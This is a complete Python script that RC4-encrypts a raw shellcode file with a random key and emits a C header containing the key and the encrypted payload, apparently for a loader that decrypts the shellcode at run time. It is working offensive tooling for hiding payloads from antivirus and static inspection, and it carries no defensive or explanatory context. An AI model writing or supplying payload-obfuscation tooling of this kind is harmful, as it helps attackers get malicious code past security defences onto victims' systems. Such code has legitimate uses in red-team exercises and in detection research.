#!/usr/bin/env python3

import sys
import os
import argparse

def rc4_encrypt(data: bytes, key: bytes) -> bytes:
    """
    Standard RC4 Key-Scheduling Algorithm (KSA) and 
    Pseudo-Random Generation Algorithm (PRGA) implementation.
    """
    S = list(range(256))
    j = 0
    out = bytearray()

    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]

    i = j = 0
    for char in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(char ^ S[(S[i] + S[j]) % 256])

    return bytes(out)

def format_c_array(data: bytes, line_length: int = 12) -> str:
    """Formats bytes into a neatly wrapped C array string."""
    hex_list = [f"0x{b:02x}" for b in data]
    lines = []
    for i in range(0, len(hex_list), line_length):
        lines.append("    " + ", ".join(hex_list[i:i+line_length]) + ",")
    return "\n".join(lines).rstrip(",") # Remove trailing comma on last line

def main():
    parser = argparse.ArgumentParser(description="Apply static RC4 encryption to raw shellcode for JIT decryption.")
    parser.add_argument("input_bin", help="Path to the raw shellcode binary file.")
    parser.add_argument("output_header", help="Path to the output C header file.")
    args = parser.parse_args()

    if not os.path.exists(args.input_bin):
        print(f"[-] Error: Input file '{args.input_bin}' not found.", file=sys.stderr)
        sys.exit(1)

    with open(args.input_bin, "rb") as f:
        plaintext = f.read()

    if len(plaintext) == 0:
        print("[-] Error: Input shellcode file is empty.", file=sys.stderr)
        sys.exit(1)

    # Generate a 16-byte random key
    key = os.urandom(16)
    ciphertext = rc4_encrypt(plaintext, key)

    # Format bytes for C array initialization
    key_formatted = format_c_array(key)
    cipher_formatted = format_c_array(ciphertext)

    header_content = f"""#pragma once

/* Static RC4 Decryption Key */
static const unsigned char rc4_key[{len(key)}] = {{
{key_formatted}
}};

/* Static RC4 Encrypted Payload */
static unsigned char shellcode[{len(ciphertext)}] = {{
{cipher_formatted}
}};
"""

    with open(args.output_header, "w") as f:
        f.write(header_content)

    print(f"[+] Successfully encrypted {len(plaintext)} bytes of shellcode.")
    print(f"[+] Output written to: {args.output_header}")

if __name__ == "__main__":
    main()